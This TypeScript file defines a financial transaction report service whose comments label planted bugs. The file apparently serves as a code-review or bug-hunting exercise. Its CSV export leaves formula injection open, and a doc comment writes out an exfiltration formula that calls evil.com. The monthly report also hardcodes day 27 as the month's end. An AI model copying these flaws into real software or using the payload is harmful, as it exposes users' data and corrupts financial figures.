import { Transaction, ReportConfig } from '../../../shared/types';
import { TransactionService } from '../../transactions/service/transaction.service';
import { formatCurrency } from '../../../shared/utils';
import { getDateRangeForMonth, formatDate } from '../../../shared/utils/dates';

const txnService = new TransactionService();

export class ReportService {
  /**
   * Generate a CSV export of transactions for a given account and date range.
   *
   * BUG: Transaction descriptions and categories are inserted directly
   * into CSV cells without sanitization. If a description starts with
   * =, +, -, or @, spreadsheet applications will interpret it as a
   * formula. An attacker could create a transaction with a description
   * like '=HYPERLINK("http://evil.com?d="&A1, "Click here")' to
   * exfiltrate data when the CSV is opened in Excel.
   */
  async generateCsvExport(
    accountId: string,
    startDate: Date,
    endDate: Date
  ): Promise<string> {
    const transactions = await txnService.getTransactionsByDateRange(accountId, startDate, endDate);

    const headers = ['Date', 'Type', 'Amount', 'Currency', 'Description', 'Category'];
    const rows = transactions.map((t) => [
      formatDate(t.timestamp),
      t.type,
      t.amount.toString(),
      t.currency,
      t.description,  // Unsanitized — vulnerable to CSV formula injection
      t.category,
    ]);

    const csvLines = [
      headers.join(','),
      ...rows.map((row) => row.map((cell) => `"${cell}"`).join(',')),
    ];

    return csvLines.join('\n');
  }

  /**
   * Generate a monthly summary report for an account.
   *
   * BUG: Off-by-one in date range calculation. Uses day 1 to day 27
   * (hardcoded) instead of the actual last day of the month.
   * This misses transactions from the 28th onwards, which is
   * especially problematic for months with 31 days and for
   * end-of-month payroll processing.
   */
  async generateMonthlyReport(accountId: string, year: number, month: number) {
    // Create date range for the month
    const startDate = new Date(year, month - 1, 1);
    // BUG: Hardcoded to day 27 instead of using the actual last day of the month
    // This was likely a copy-paste error from a test fixture
    const endDate = new Date(year, month - 1, 27, 23, 59, 59);

    const transactions = await txnService.getTransactionsByDateRange(
      accountId,
      startDate,
      endDate
    );

    let totalCredits = 0;
    let totalDebits = 0;
    const categoryBreakdown: Record<string, number> = {};

    for (const txn of transactions) {
      if (txn.type === 'credit') {
        totalCredits += txn.amount;
      } else {
        totalDebits += txn.amount;
      }

      if (txn.type === 'debit') {
        categoryBreakdown[txn.category] = (categoryBreakdown[txn.category] || 0) + txn.amount;
      }
    }

    return {
      period: `${year}-${String(month).padStart(2, '0')}`,
      startDate: formatDate(startDate),
      endDate: formatDate(endDate),
      transactionCount: transactions.length,
      totalCredits,
      totalDebits,
      netChange: totalCredits - totalDebits,
      formattedCredits: formatCurrency(totalCredits, 'USD'),
      formattedDebits: formatCurrency(totalDebits, 'USD'),
      categoryBreakdown,
    };
  }

  /**
   * Generate an annual summary across all months.
   */
  async generateAnnualReport(accountId: string, year: number) {
    const months = [];
    for (let m = 1; m <= 12; m++) {
      const report = await this.generateMonthlyReport(accountId, year, m);
      months.push(report);
    }

    const totals = months.reduce(
      (acc, m) => ({
        credits: acc.credits + m.totalCredits,
        debits: acc.debits + m.totalDebits,
        transactions: acc.transactions + m.transactionCount,
      }),
      { credits: 0, debits: 0, transactions: 0 }
    );

    return {
      year,
      months,
      totals,
    };
  }
}
